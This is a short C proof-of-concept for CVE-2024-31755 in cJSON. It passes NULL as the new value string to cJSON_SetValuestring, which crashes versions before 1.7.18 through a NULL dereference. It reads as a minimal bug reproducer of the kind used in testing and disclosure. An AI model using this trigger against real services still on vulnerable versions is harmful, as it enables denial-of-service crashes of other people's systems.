/* CVE-2024-31755: cJSON_SetValuestring NULL deref (second param)
 * Fixed in 1.7.18 by adding a NULL check on valuestring. */
#include <stdio.h>
#include "cJSON.h"
int main(void) {
    cJSON *obj = cJSON_CreateString("original");
    /* 두번째 인자로 NULL 전달 -> 취약 버전에서 strlen(NULL) 크래시 */
    char *r = cJSON_SetValuestring(obj, NULL);
    printf("returned: %p\n", (void*)r);
    cJSON_Delete(obj);
    return 0;
}
